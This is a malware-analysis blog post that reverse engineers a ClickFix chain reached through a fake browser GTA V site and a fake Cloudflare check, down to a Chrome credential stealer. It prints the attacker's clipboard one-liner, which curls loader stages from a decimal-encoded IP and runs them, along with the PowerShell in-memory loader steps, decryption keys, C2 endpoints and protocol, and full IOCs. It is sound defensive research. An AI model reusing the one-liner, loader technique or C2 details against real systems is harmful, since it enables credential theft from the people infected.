---
title: 'Reverse Engineering a ClickFix Malware Chain'
date: "2026-12-11"
description: "I was looking for the famous GTA V browser port and ended up on a fake Cloudflare check that wanted me to paste something into Win+R. So obviously I didn't, and took the whole thing apart instead. Six layers, one image stored backwards, and a Chrome cookie stealer at the end."
tags: ["malware", "reverse engineering"]
related: ["how-to-start-reverse-engineering", "reverse-engineering-tools-i-use"]
# Open items:
# CHECK 4: look up tophelmetcams.com, payload SHA-256 and imphash on VirusTotal / URLhaus / MalwareBazaar / ThreatFox (abuse.ch needs a browser, it blocks scripts). Update "So what is it?" if there's a match.
# CHECK 6: all reported 2026-12-12 (NameSilo, Cloudflare x2, Namecheap, UFO Technologies, GCS, URLhaus, Safe Browsing). Add outcomes to "Reporting" as replies come in.
# Decide whether to publish the scripts (e.g. a GitHub repo linked from the Appendix). Don't publish samples.
# Malicious URLs are real links marked "unsafe" (warning dialog before opening). Never defang.
---

> [!CAUTION]
> Everything below is live malware infrastructure. Links marked unsafe go to the real malicious sites and only open after a warning. Don't open them outside an isolated VM, and don't run any of the commands on your real machine.

> [!NOTE]
> I had Claude write this post up from my notes. Everything else is mine.

## TL;DR

I was looking for the famous browser port of GTA V that someone made, and instead I ended up on a fake Cloudflare "verify you are human" page that wanted me to paste a command into the Windows Run box. Obviously I didn't run it, out of curiosity I took it apart layer by layer instead:

| # | Layer | Protection | How I got through |
|---|---------------------------|--------------------------------------------------|--------------------------------------------------------|
| 0 | Clipboard one-liner (cmd) | String tricks, decimal IP                        | Read it                                                |
| 1 | `with48.txt`              | None                                             | Read it                                                |
| 2 | `S506.ps1`                | 16-word substitution cipher, char-offset arrays  | Static decode in Python                                |
| 3 | `w46j.bba` → x64 stub     | AES-256-CBC                                      | Key from the PowerShell                                |
| 4 | 8.3 MB PE                 | XTEA + LLVM-style obfuscation                    | Reversed the stub, reimplemented XTEA                  |
| 5 | 567 KB memory image       | CryptoAPI AES-256, ipinfo.io sandbox check       | Emulated Stage 4, hooked `CryptImportKey`              |
| 6 | 500 KB final payload      | AES-256 again + whole image stored **backwards** | Static: spotted the reversal, reimplemented the loader |

At the bottom of all that there's a 64-bit C++ **stealer/loader** that can do:
- Chrome credential theft, including an **App-Bound Encryption bypass** delivered as injected shellcode over a named pipe
- PowerShell execution with an **AMSI bypass**
- MSI installs
- process injection into `explorer.exe` and `RuntimeBroker.exe`
- `RunOnce` persistence

It talks to [https://tophelmetcams.com/nfront.php](https://tophelmetcams.com/nfront.php "unsafe: live C2 endpoint of the stealer") with RC4 + Base64-encrypted JSON. I couldn't match it to any known family with actual evidence, so for now I'm calling it **unidentified**. All the keys, hashes and IOCs are at the end if that's what you're here for.

## How I worked

- **Getting the files and the one dynamic step (Stage 4 emulation)** happened in an isolated Windows VM: snapshot, NAT, no shared folders, no shared clipboard.
- **Everything else was static:** Python (capstone, pefile, cryptography, numpy) on the files. No stage ever ran on a real Windows system, and I kept all samples with a `.bin` extension.
- **Tools:** IDA Free, Python, gcc, and Mandiant's speakeasy (Stage 4 only).
- I worked on this with Claude (Anthropic's AI assistant). I've never seen anything this layered before, so it did the initial deobfuscation with me, and after that I used it to write the Python scripts so the workflow was faster and smoother. Everything else is mine, and every claim below is tied to bytes I can reproduce.

---

## How I found it

1. I was searching for a **GTA V browser port** someone had built.
2. One of the results was a site full of "playable in the browser" versions of big commercial games, which is a classic malware/adware lure, because there's no way those games actually run in a browser.
3. The game page was [https://bigpicture.playtab.fun/game/gta-5](https://bigpicture.playtab.fun/game/gta-5 "unsafe: fake browser-game site that leads to the ClickFix page").
4. Pressing **Play** sent me through an ad chain that ended on [https://rtlevd.otakuprofitlab.pics/?nXMy350DoXZl6TmP3UWTecsB7u](https://rtlevd.otakuprofitlab.pics/?nXMy350DoXZl6TmP3UWTecsB7u "unsafe: fake Cloudflare check that copies a malicious command to your clipboard. Do not paste anything it gives you"), a fake Cloudflare check. The page had already copied a command to my clipboard and told me to "verify" with **Win+R → Ctrl+V → Enter**.
5. I didn't. I kept the page open (which ended up mattering, see "Mistake 2") and started pulling the payloads.

![PlayTab's GTA 5 page with a 'One ad and you're in' popup](/images/blog/clickfix-gta-v-chrome-stealer/playtab.png)

*The "GTA 5 in your browser" page. You press Play, "watch the ad", and you end up on the fake Cloudflare check.*

![Fake Cloudflare human verification asking for Win+X, I, Ctrl+V, Enter](/images/blog/clickfix-gta-v-chrome-stealer/fake-cloudflare.png)

*This isn't the exact page I got, that one is gone now, so here's a similar one from another ClickFix campaign. Same idea, this one just goes through Win+X → Terminal instead of Win+R.*

This is called **ClickFix**. The victim runs the attacker's code by themselves, so there's no exploit, no download prompt and nothing for the browser to scan. Everything after that runs as `cmd.exe` and `powershell.exe` under `explorer.exe`.

Source: [u/3_Seagrass - Reddit](https://www.reddit.com/r/CloudFlare/comments/1uilyoi/anyone_seen_this_verification_test_before/)

## Stage 0: the clipboard one-liner

```powershell
set "__VS_WIN_64BIT=true"& set s=rl& set w=cu& cd %tmp%&& call %w%%s% -sLo %tmp%\with48.txt 1566454806/670?uVZCn5&& call %w%%s% -sLo %tmp%\S506.ps1 1566454806/671?uVZCn5&& for /f "delim%SystemRoot:~-1,1%=" %i in (with48.txt) do %i
```

| Fragment                        | Really is                     | Why                                        |
|---------------------------------|-------------------------------|--------------------------------------------|
| `set "__VS_WIN_64BIT=true"`     | Unused variable               | Looks like Visual Studio tooling           |
| `set s=rl& set w=cu` → `%w%%s%` | `curl`                        | The word "curl" never appears              |
| `1566454806`                    | `93.94.52.22`                 | Decimal IPv4: 93·2²⁴ + 94·2¹⁶ + 52·2⁸ + 22 |
| `-sLo …/670?<token>`            | Download `with48.txt`         | Silent, follows redirects                  |
| `-sLo …/671?<token>`            | Download `S506.ps1`           | The real loader                            |
| `"delim%SystemRoot:~-1,1%="`    | `"delims="`                   | Last char of `C:\Windows` is `s`           |
| `for /f … do %i`                | Run each line of `with48.txt` | The real command stays off the clipboard   |

`%i` (not `%%i`) only works at an interactive prompt, so this was written for the Run dialog. And since the actual command gets fetched from the server, the operator can change it whenever they want without touching the lure page.

The 93.94.52.x range is announced by AS215540 (GLOBAL CONNECTIVITY SOLUTIONS LLP). In RIPE it's registered to an address in Wales, and it geolocates to Frankfurt, Germany.

### Fetching safely, and three mistakes

**Mistake 1: `curl` isn't curl in PowerShell.** In Windows PowerShell `curl` is an alias for `Invoke-WebRequest`, so it just asked me for a `Uri` like an idiot. You need `curl.exe`, which is also why the malware runs from cmd and not PowerShell.

**Mistake 2: the tokens expire.** My first downloads came back as 0 bytes. The `?token` is generated per visit and dies pretty quickly, so I reloaded the lure, got a fresh one and it worked straight away. Cheap trick, but it screws over anyone who finds the URL in logs later.

```powershell
curl.exe -L "http://1566454806/670?uVZCn5" -o with48.txt.bin
curl.exe -L "http://1566454806/671?uVZCn5" -o S506.ps1.bin
```

(Same decimal IP form and curl User-Agent as a real victim would send.)

**Mistake 3: I didn't notice the second download got cut off.** If you look at the screenshot below, the server said `Content-Length: 556869`, curl died with "Recv failure: Connection was reset" and I ended up with 454,469 bytes. I only noticed this while double checking everything for this post. Luckily the part that got cut off is the very end of the decoy window code, so everything that matters (download, decrypt, run) is in my copy. More on that below.

![PowerShell in the VM downloading with48.txt and S506.ps1 with curl.exe](/images/blog/clickfix-gta-v-chrome-stealer/gathering-files-inside-vm.png)

*Pulling both stages inside the VM with a fresh token. `with48.txt` is 50 bytes, `S506.ps1` should be 556,869 but the connection got reset at 454,469. On the right you can see the start of the word soup.*

## Stages 1–2: the PowerShell loader

**`with48.txt`** is one line: `powershell.exe -w h -nop -ep bypass -File S506.ps1`. So a hidden window, no profile and the execution policy bypassed.

**`S506.ps1`** (all on one line, 556,869 bytes according to the server) builds its sensitive strings from integer arrays plus an offset:

```powershell
$a=@(-26181,-26165,-26150,-26159,-26152,-26148,-26198,-26156,-26153,-26165,-26157)
for($i=0;$i -lt $a.Length;$i++){$s+=[char]([int64]$a[$i]+26264)}   # "ScriptBlock"
```

Then it runs `[ScriptBlock]::Create(...)` on a giant string made of **16 English words**: `paintedness`, `retropulmonary`, … `pseudobenthonic`. Each word's position in a stored key list is one hex digit and two words make a byte. Why words and not hex or Base64? Because real words keep the entropy looking like normal text. Decoded statically:

```python
key = "paintedness retropulmonary … pseudobenthonic".split()
stage2 = bytes.fromhex("".join("%x" % key.index(w) for w in blob.split()))
```

![S506.ps1 opened in a text editor, a wall of English words](/images/blog/clickfix-gta-v-chrome-stealer/S506.ps1.png)

*`S506.ps1` in a text editor. Hundreds of KB of `hagiographic waterboard starkness reburden`, totally normal PowerShell.*

My cut off copy decodes to about 20 KB of inner script (the full one would be around 25 KB), and it does this:
1. Declares Win32 APIs in an `Add-Type` class `TR1991`.
2. Hides the console with `ShowWindow(GetAncestor(GetConsoleWindow(), 3), 0)`, where `3` is `GA_ROOTOWNER`, and if that returns nothing it just hides the console window itself. My guess is that's for when the console is hosted inside Windows Terminal.
3. Downloads [http://93.94.52.22/yrjrs/w46j.bba](http://93.94.52.22/yrjrs/w46j.bba "unsafe: downloads the encrypted Stage 3 payload") with `WebClient.DownloadData`. Static path, no token this time.
4. Decrypts it with **AES-256-CBC**, key `vI3tPnPbOaVgwSLaZ0Z/4owKRn0dvBJvTBLoqc5Va6I=` (Base64) and the first 16 bytes of the file as the IV.
5. Runs it in memory: `VirtualAlloc(RW)` → copy → `VirtualProtect(RWX)` → `CreateThread`, and then sleeps forever.

There's also a decoy. The script pops up a borderless WPF window titled **"CloudTrust Auth"** with a Cloudflare-style logo, "Verifying you are human…" and a progress bar, so the victim just sits there watching it while the payload loads. That window is the part where my copy ends.

## The IDA detour

I loaded `w46j.bba` into IDA as raw x64 and got nothing but random `dq` values, and my first thought was *"most obfuscated malware I've ever seen."* Like bro, it wasn't, it was **ciphertext**. The size should've told me right away: 8,336,496 = 16 + 521,030 × 16, which is exactly an IV plus whole AES blocks.

![IDA showing w46j.bba as nothing but dq values](/images/blog/clickfix-gta-v-chrome-stealer/ida.png)

*"Most obfuscated malware I've ever seen." It was just AES lol.*

> [!TIP]
> Check the entropy and whether the size fits some format *before* you start reversing. Ciphertext and packed code look exactly the same in a disassembler.

Side note: at one point I didn't have the original download at hand, so I rebuilt it byte for byte from IDA's `.asm` export (348k `db/dw/dq` lines), and it matched the input SHA-256 IDA had recorded.

## Stage 3: a position-independent XTEA stub with its own PE loader

AES decryption gave valid PKCS7 padding and real x64 code. The stub uses the classic `call`/`[rsp]` trick to find its own address and then calls a main routine with:
- the encrypted payload at `base+0xE50`
- the length `0x7F2600`
- a 16-byte key at `base+0x8D`

| Offset | Routine |
|---------|-----------------------------------------------------------------------------------------------------------------------------------|
| `0x0FA` | CRC32 (`0xEDB88320`)                                                                                                              |
| `0x1AA` | PEB walk; modules matched by CRC32 of the lower-cased name (`0x6AE69F02` = kernel32.dll, `0x84C05E40` = ntdll.dll; both verified) |
| `0x3AA` | Export lookup by CRC32                                                                                                            |
| `0xC3A` | **XTEA** decipher: 32 rounds, delta `0x9E3779B9`                                                                                  |
| `0xA6A` | Manual PE loader: relocations (DIR64), imports by name and ordinal, TLS callbacks, entry point                                    |

I reimplemented XTEA in C and in numpy (all 1,041,600 blocks in under a second), and the output starts with `MZ`.

## Stage 4: the LLVM-obfuscated program

| Property     | Value                                                                         |
|--------------|-------------------------------------------------------------------------------|
| Type / size  | PE32+ GUI, 8,332,800 bytes, `.text` 7.7 MB                                    |
| Toolchain    | No Rich header, UCRT imports, MinGW-style TLS: consistent with LLVM/MinGW     |
| Imports      | 17 KERNEL32 + CRT; nothing for network, crypto or files                       |
| Version info | "The Admin Core" / "Admin Handle Validator" / `admin_handle_validator` (fake) |
| Timestamp    | 2025-12-22 13:26:44 UTC                                                       |

In the first 2 MB of `.text` about one instruction in eight is a `jmp`. The obfuscation has:
- **control-flow flattening**
- **junk instructions** (`mov r11, r11`, `xchg r10, r10`, `xor eax, 0`)
- **constants built at runtime** with XOR
- a deliberate **CPU-burn loop** that rebuilds a CRC table on every single call, which costs milliseconds on real hardware and minutes in an emulator

![IDA text view of sub_140001680 full of junk instructions and jumps](/images/blog/clickfix-gta-v-chrome-stealer/0x140001680.png)

*`sub_140001680`, full of `xchg r10, r10`, `add rax, 0` and a jmp every few lines. And what does all of it do? It XORs two 64-bit constants, rotates the result by 21 and writes `0x6C6C642E` plus a zero byte, which is just `.dll`.*

![IDA text view of sub_140051F80 with dead stores and junk moves](/images/blog/clickfix-gta-v-chrome-stealer/0x140051F80.png)

*Same thing in `sub_140051F80`, values getting stored and read straight back for no reason, `mov rbx, rbx`, `mov rdi, rdi` and then a jump somewhere else.*

![Start of sub_1400F77A0 storing random constants](/images/blog/clickfix-gta-v-chrome-stealer/0x1400F77A0.png)

*The start of `sub_1400F77A0`, random constants going on and off the stack...*

![Hex-Rays output of sub_1400F77A0 as a long list of constant assignments](/images/blog/clickfix-gta-v-chrome-stealer/0x1400F77A0-decompilation.png)

*...and the decompiler's take on it. The junk folds away and it's just filling a table with constants.*

![Hex-Rays output of sub_14005AC30, hundreds of calls with offsets](/images/blog/clickfix-gta-v-chrome-stealer/0x14005AC30.png)

*`sub_14005AC30`, the biggest function in the binary (51 KB, 1,536 basic blocks). Line 1,496 and it's still going.*

### Emulating it, and catching the key at the API boundary

Reading 7.7 MB of flattened code by hand was not happening, so I ran it under **speakeasy** (in the VM, no network).
- **Run 1** (default 60 s): only CRT start-up and the CRC loop.
- **Run 2** (1,500 s limit, about 205M instructions): the API log finally showed something.

```asm
VirtualAlloc(0, 0x8a8f0, …, PAGE_READWRITE)
CryptAcquireContextW(…, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)
CryptImportKey(…, len 0x2c)          ; PLAINTEXTKEYBLOB: 12-byte header + 32-byte key
CryptSetKeyParam(…, KP_IV, 0x50038)
<access violation writing 0xB>       ; possibly a deliberate anti-emulation fault
```

The crash didn't even matter, because by then the secrets had already gone through an API call. **Run 3** hooked `CryptImportKey` and `CryptSetKeyParam` and dumped the key blob, the IV and the 567 KB buffer:

- key `c8546ca8bc45f5a2347ea9ed755bc8de42a343d55389a62b68829b49663912f8`
- IV `b9ecb326b9f2881ae564abac221a4e65`
- ciphertext at buffer+0x48

## Stage 5: the anti-sandbox gate, and a wrong assumption

The decrypted 567,456-byte image had readable but **reversed** strings in it. Read forwards, they're a complete browser-like request:

```
GET /what-is-my-ip HTTP/1.1
Host: ipinfo.io
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) … Chrome/120.0.0.0 Safari/537.36
… full Chrome header set …
ASN type   <td>   </td>   <span>   </span>   hosting
```

The loader fetches ipinfo.io's human-readable page, scrapes the **"ASN type"** cell, and if it says **`hosting`** the payload never gets decrypted. Sandboxes and cloud VMs almost always sit on hosting ASNs, so if you detonate this from a VPS you'll just see a harmless program.

At this point I assumed only the strings were reversed and the rest of the image was laid out normally, so code from 0xCC0 to 0x10000 and then 501,920 bytes of encrypted payload. I searched that "code" for crypto constants (AES S-box, ChaCha, TEA delta, CRC32, FNV, RC4 init), found nothing, and that was the end of my first pass.

## Stage 5, second look: the whole image is backwards

On the second pass I actually disassembled the "code" region properly and the epilogues looked wrong. Plain offset `0xCC0` reads:

```
90 90 90 … 90 c3 5d 40 c4 83 48
```

Read **backwards** that's `48 83 c4 40 5d c3 90 90…`, which is `add rsp,0x40; pop rbp; ret; nop…`. And further in, at plain offset `0xD6C9`, `ec 81 48 e5 89 48 55` reversed is `push rbp; mov rbp,rsp; sub rsp,…`.

So it wasn't just the strings, **the entire image was reversed**. Two more things fell out of that:

- The last 12 bytes of the buffer are `0C × 12`, which is **PKCS#7 padding**, so Stage 4 called `CryptDecrypt` in a way that left the padding in place.
- That means the real image is `R = reverse(stage5[:-12])`, 567,444 bytes.

Read the right way round, the layout is pretty obvious:

| R offset  | Content                                                                                                                        |
|-----------|--------------------------------------------------------------------------------------------------------------------------------|
| `0x00000` | `E8 58 A4 07 00`, a `call` over the data. It pushes the address of the next byte (the context struct) and jumps to the loader. |
| `0x00005` | ctx: `u32 size = 0x7A410`, `u32 flags = 3`, two zeroed pointers                                                                |
| `0x0001D` | **32-byte AES-256 key**                                                                                                        |
| `0x0003D` | **16-byte IV**                                                                                                                 |
| `0x0004D` | 0x7A410 bytes of ciphertext, ending exactly where the code starts                                                              |
| `0x7A45D` | x64 loader code (unoptimised, frame-pointer style)                                                                             |
| `0x8A474` | the config strings above (now forwards)                                                                                        |

That's also why my constant search found nothing, there was no custom cipher to find. The loader code itself is plain:

| Function | Does |
|-----------|----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| `0x7A45D` | `pop rcx` (ctx), align the stack, call main                                                                                                                                                              |
| `0x7A474` | `if (gate()) return;` → `unpack(ctx)` → map the PE (`SizeOfImage`, relocations, imports) → call `AddressOfEntryPoint`                                                                                    |
| `0x8960F` | gate = `0x889EE() \|\| 0x8905C()`. This is the only code that touches `ipinfo.io`, `ASN type` and `hosting`. I didn't trace every step of it.                                                            |
| `0x7D42B` | unpack: `flags & 1` → decrypt; `flags & 2` → **reverse the output**; `flags & 4` → RWX                                                                                                                   |
| `0x7D1C4` | CryptoAPI AES, identified by its argument constants: `PROV_RSA_AES (0x18)`, `CRYPT_VERIFYCONTEXT`, a `PLAINTEXTKEYBLOB {08 02 0000, CALG_AES_256 0x6610, 0x20}`, `KP_IV (1)`, `CryptDecrypt(Final=TRUE)` |

So Stage 5 is **the same packer format a second time**, with a key blob, ciphertext at ctx+0x48 and a "reverse" flag. The Stage 4→5 layer used exactly the same format, and that's how its output ended up backwards in the first place.

## Stage 6: decryption

Decryption is AES-256-CBC with PKCS#7 and then a byte reversal:
- key `79e9642c51f5dced9d7a554c880c01b2028b16ba2977267aa46c18cd11008788`
- IV `26f2a0e3277fd586f77e190d5eb41f15`

```python
def unpack_stage6(stage5_plain: bytes) -> bytes:
    n = stage5_plain[-1]; assert stage5_plain[-n:] == bytes([n]) * n      # leftover PKCS#7
    R = stage5_plain[:-n][::-1]                                           # image is stored backwards
    assert R[0] == 0xE8                                                   # call-over-data
    size, flags = struct.unpack_from("<II", R, 5)
    key, iv = R[0x1D:0x3D], R[0x3D:0x4D]
    data = R[0x4D:0x4D + size]
    dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    u = padding.PKCS7(128).unpadder()
    out = u.update(dec.update(data) + dec.finalize()) + u.finalize()
    return out[::-1] if flags & 2 else out
```

The padding validated and the output starts with `MZ\x90\x00`, a 500,736-byte PE. Finally.

## The final payload

### Triage

| Property | Value |
|---------------------------|-----------------------------------------------------------------------|
| SHA-256                   | `4853744d86791446685bf0506910eb7cf8db9e4f4a3a28216b5d489710edf267`    |
| Type                      | PE32+ x64 GUI EXE, 500,736 bytes                                      |
| Compiler                  | MSVC, linker 14.44 (VS 2022 17.14 era), C++ with STL and exceptions   |
| Timestamp                 | 2026-12-08 19:14:25 UTC (three days before I found it; can be forged) |
| imphash                   | `0d510bb2bec6e3064190bb36b9ec0ba7`                                    |
| PDB / resources / overlay | none                                                                  |
| `.data` entropy           | 6.97: about 14 KB of encrypted tables                                 |

**The import table is a decoy.** It lists 296 KERNEL32 functions (`SetComputerNameW`, `BuildCommDCBW`, `GetFirmwareEnvironmentVariableW`…), but they only get called with all-zero arguments, inside opaque predicates that never fire. For example the RC4 routine calls a bunch of them `if (buffer_pointer == 0x8888)`. So anything that judges the file by its imports just sees a weird but boring program. The real APIs come from DLL names built as stack strings, an FNV-1a-64 hash routine and an encrypted API name table.

The `.rdata` section is also padded with keyboard-mash strings (`hCeGp94llpsyUk1f5`, `UIHAUIGFHEASHGSA`, `aeiuaeihu`…) that nothing references, idk who they thought they were fooling with that.

### Three string-protection schemes

I found each one by building an RIP-relative cross-reference index (from the `.pdata` function list) of every code reference into the high-entropy `.data` region. Pairs of references fell out of that, a "blob + key" passed together into the same few functions.

1. **RC4** (`0x37CA0`): textbook KSA and PRGA, wrapped in the junk branches from above. Used for NUL-separated string tables and for C2 traffic.
2. **A table container** (`0x3C290` / `0x3C550`): `u32 count; count × {u32 type, u32 len}; data…`. Entries of type 4 are RC4'd with a 16-byte key that's passed **per call**, so the same table can use different keys for different entries.
3. **A custom 64-bit Feistel cipher** (`0x38300`), used for embedded shellcode:

```python
# per 8-byte block, key = 4 × u32, 48 rounds
for r in range(47, -1, -1):
    t = v0
    f = (((v0 << 6) ^ (v0 >> 8)) + v0) & M
    v1 = (v1 - (f + k[r % 4] + r)) & M
    v0, v1 = v1, t
```

It's shaped like TEA but there's no delta constant, which is exactly why a constant-based crypto scan misses it.

### Decrypted configuration

**C2 table** (`0x76C50`; the entries use four different keys):

```
tophelmetcams.com
nfront.php
nback.php
powershell
https://%s/%s
https://%s/%s?a=%s
Content-Type: application/x-www-form-urlencoded
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Vivaldi/5.3.2679.68
```

**Chrome table** (`0x76DC0`):

```
os_crypt   encrypted_key   \Google\Chrome\User Data\Local State   \Google\Chrome\User Data
\Google\Chrome\Application\chrome.exe   \Local State   Google Chrome
D:(A;;GA;;;WD)            ← SDDL: Everyone, GENERIC_ALL
Svie24xHm5.png  jaw9Bytr4W.png
```

**Native-messaging manifest fields** (`0x76F70`): `name`, `path`, `allowed_origins`, `chrome-extension://%s/`

**Dynamically resolved APIs** (RC4 table, `0x769E0`):
- `InitializeProcThreadAttributeList`, `UpdateProcThreadAttribute`: parent-PID spoofing when spawning processes (inferred)
- `CoCreateInstance`, `CoSetProxyBlanket`, …: COM
- `NetGetJoinInformation`: domain-join check

**Other:**
- `SOFTWARE\Microsoft\Windows\CurrentVersion\` combined with the stack string `RunOnce`
- path macros (`%AppData%`, `%LocalAppData%`, `%Temp%`, `%SysWow64%`, …)
- a GUID-style ID format string

**Stack strings:**
- `Amsi.dll`, `AmsiScanBuffer`, `AmsiScanString`, `LdrLoadDll`, `powershell`
- `msiexec.exe` with `/i "%s"`
- `explorer.exe` (System32 and SysWOW64), `RuntimeBroker.exe`
- `Microsoft.NET\Framework64\v4.0.30319\csc.exe`
- `appbound`
- `\\.\pipe`

### C2 protocol

Function `0x3A10` builds and sends the beacon:

1. A JSON-like object whose **keys are 8-hex-digit tokens** (`44EFF14D`, `23811AAC`, …). The tokens come from a 108-entry RC4 table, so the field names tell you nothing.
2. **RC4** with a 31-byte key: `10dda87d124c6c60368b7b814dad0279c3c7f03e86d58df8d9458523b24ea1`.
3. Standard **Base64**. The alphabet gets generated at runtime (A–Z, a–z, 0–9, `+`, `/`), so it never shows up as a string.
4. **POST** to [https://tophelmetcams.com/nfront.php](https://tophelmetcams.com/nfront.php "unsafe: live C2 endpoint of the stealer") as `application/x-www-form-urlencoded` with a Vivaldi UA. There's a second endpoint, `nback.php?a=%s`, which is probably for tasks or results.

### The embedded Chrome App-Bound Encryption bypass

Since Chrome 127, cookie and password keys are protected with **App-Bound Encryption**. The key in `Local State` can only be unwrapped by Chrome's elevation service, and only for a caller that is Chrome itself. This payload's answer to that is a Feistel-encrypted x64 shellcode blob (6,640 bytes), and decrypted it contains:

```
"app_bound_encrypted_key":"
\Google\Chrome\User Data\Local State
CoCreateInstance  CoSetProxyBlanket  SysAllocStringByteLen  CryptStringToBinaryA  SHGetFolderPathA
{1BF5208B-295F-4992-B5F4-3A9BB6494838}
\\.\pipe\
```

The main payload sets up a **named-pipe server** and serves this blob from it (function `0x8F60`). If you put that together with the `chrome.exe` path and the injection code, the flow is most likely this (inferred, I didn't run it):
1. Start or inject into Chrome.
2. From inside Chrome, call the elevation service over COM to decrypt the App-Bound key.
3. Send the key back to the stealer through the pipe.

There are two more embedded blobs:
- a 3 KB x64 PE-mapping stub (Feistel-encrypted, with its own key)
- a 2.5 KB **32-bit** shellcode loader (RC4-encrypted in `.rdata`), most likely for injecting into the SysWOW64 `explorer.exe`

### Capability summary

| Capability | Evidence |
|-------------------------------------------------------|-----------------------------------------------------------------|
| Chrome credential/cookie theft incl. App-Bound bypass | Chrome table, ABE shellcode, named pipe, `appbound`             |
| Malicious browser-extension plumbing                  | Native-messaging manifest fields                                |
| Run PowerShell with AMSI disabled                     | `powershell`, `Amsi.dll`, `AmsiScanBuffer/String`, `LdrLoadDll` |
| Install MSI payloads                                  | `msiexec.exe /i "%s"`                                           |
| Process injection                                     | explorer/RuntimeBroker strings, 32- and 64-bit stubs            |
| Persistence                                           | `…\CurrentVersion\` + `RunOnce`                                 |
| Recon                                                 | `NetGetJoinInformation`, GUID host ID                           |
| Sandbox evasion (loader)                              | ipinfo.io hosting-ASN check                                     |

## So what is it?

**Unidentified.** I compared what I could against the families that usually sit behind ClickFix (Lumma, StealC, Vidar, Rhadamanthys, Amatera/ACR), and their documented C2 formats and config layouts don't match `nfront.php` / `nback.php`, hex-token JSON keys and RC4+Base64 bodies. And I'm not gonna name a family based on vibes.

What I can say with evidence is that it's a **modern infostealer/loader hybrid**, built in C++ with MSVC, compiled days before delivery (the C2 domain was registered at NameSilo on 2026-12-08, the same day the payload was compiled, and uses Cloudflare for DNS), protected by decoy imports and three home-made string schemes, and it ships its own Chrome App-Bound Encryption bypass.

## Reporting

Everything above was live on 2026-12-11. On 2026-12-12 I reported the infrastructure to everyone who could take part of it down:

| Reported to                                  | What                                  | Why                                                 |
|----------------------------------------------|---------------------------------------|-----------------------------------------------------|
| **NameSilo**                                 | `tophelmetcams.com`                   | Registrar of the C2 domain                          |
| **Cloudflare**                               | `tophelmetcams.com`                   | The domain uses Cloudflare's nameservers            |
| **Namecheap**                                | `otakuprofitlab.pics`                 | Registrar of the fake Cloudflare check domain       |
| **Cloudflare**                               | `otakuprofitlab.pics`                 | Proxies the fake check, which impersonates Cloudflare |
| **Google Safe Browsing**                     | the fake Cloudflare check URL         | Gets it blocked in Chrome                           |
| **UFO Technologies Ltd** (AS201738)          | `109.238.86.112`                      | Hosts the C2 server                                 |
| **Global Connectivity Solutions** (AS215540) | `93.94.52.22`                         | Hosts the delivery server (Stages 1–3)              |
| **URLhaus** (abuse.ch)                       | the Stage 3 URL and both C2 endpoints | Feeds blocklists used by a lot of security products |

Every report had the hashes, the URLs and a link to this post.

Cloudflare answered within minutes that it doesn't serve the content. The domain uses Cloudflare only for DNS, not its proxy, and resolves straight to the real server, `109.238.86.112`. That's how the C2 IP ended up in the IOCs. The fake check is different: `otakuprofitlab.pics` (registered at Namecheap on 2026-12-07, a day before the C2 domain) *is* behind Cloudflare's proxy. That report came back with "no longer accessible": the tokenized URL from 2026-12-11 was already dead by the time they checked. That's the whole point of rotating subdomains and per-visit tokens. By the time anyone reports a URL, it's gone.

NameSilo sent a canned reply: they're "solely the registrar" and don't control the site's content. It came with a list of UDRP providers, DMCA tips and advice to use antivirus. None of that fits a domain that runs a stealer's C2. I'll update this section if anything happens to the domain or the servers.

## IOCs

### Network

| Type   | Indicator                                                                                                           | Role                                |
|--------|---------------------------------------------------------------------------------------------------------------------|-------------------------------------|
| URL    | [https://bigpicture.playtab.fun/game/gta-5](https://bigpicture.playtab.fun/game/gta-5 "unsafe: lure site")          | Lure site (fake browser game)       |
| Domain | `otakuprofitlab.pics` (Namecheap, Cloudflare proxy)                                                                 | Fake Cloudflare check domain        |
| URL    | `https://rtlevd.otakuprofitlab.pics/?<token>`                                                                       | Fake Cloudflare ClickFix page       |
| IP     | `93.94.52.22` (written `1566454806`)                                                                                | Delivery server                     |
| URL    | `http://93.94.52.22/670?<token>`, `/671?<token>`                                                                    | Stage 1, Stage 2 (per-visit tokens) |
| URL    | [http://93.94.52.22/yrjrs/w46j.bba](http://93.94.52.22/yrjrs/w46j.bba "unsafe: encrypted Stage 3 payload download") | Encrypted Stage 3                   |
| URL    | `https://ipinfo.io/what-is-my-ip`                                                                                   | Abused for the sandbox check        |
| Domain | [tophelmetcams.com](https://tophelmetcams.com "unsafe: C2 server of the stealer")                                   | **C2**                              |
| IP     | `109.238.86.112` (UFO Technologies Ltd, AS201738)                                                                   | **C2 server** (resolved 2026-12-12) |
| URL    | [https://tophelmetcams.com/nfront.php](https://tophelmetcams.com/nfront.php "unsafe: C2 beacon endpoint")           | C2 beacon (POST)                    |
| URL    | `https://tophelmetcams.com/nback.php?a=<…>`                                                                         | C2 secondary endpoint               |
| UA     | `… Chrome/114.0.0.0 Safari/537.36 Vivaldi/5.3.2679.68`                                                              | C2 User-Agent                       |

### Host

| Indicator                                                                   |
|-----------------------------------------------------------------------------|
| `%TEMP%\with48.txt`, `%TEMP%\S506.ps1`                                      |
| `powershell.exe -w h -nop -ep bypass -File S506.ps1`                        |
| RunMRU entry containing `1566454806` or `__VS_WIN_64BIT`                    |
| `Add-Type` class `TR1991`; WPF window "CloudTrust Auth"                     |
| `…\CurrentVersion\RunOnce` value written by the payload                     |
| Named pipe served by a non-Chrome process and read from inside `chrome.exe` |
| File names `Svie24xHm5.png`, `jaw9Bytr4W.png` (role unknown)                |

### Hashes (SHA-256)

| Artifact                           | Bytes     | SHA-256                                                            |
|------------------------------------|-----------|--------------------------------------------------------------------|
| w46j.bba (encrypted Stage 3)       | 8,336,496 | `6bf967988794651e3431ef0e36fc6b5f5dda6ffc795881590ada7f1eef4841bd` |
| Stage 3 shellcode                  | 8,336,464 | `8b11906acb9f5a0dc7797259c56b49fcfb870cad531eff2da8886e693d101d0d` |
| Stage 4 program                    | 8,332,800 | `d0db4dc9d4625004f9cb3df3d4cc47db7ca0a14d4ef97fc971ab70df713638b2` |
| Stage 5 encrypted buffer           | 567,536   | `efd36a385d1633a6bd0764624cbccaa501dbdcd305a072ce427a476e5f1ee13b` |
| Stage 5 decrypted (reversed) image | 567,456   | `31d9515e34c570eebe25e74dbfa1eed2acf90b2b784c0f48d92a3b1e5bef2460` |
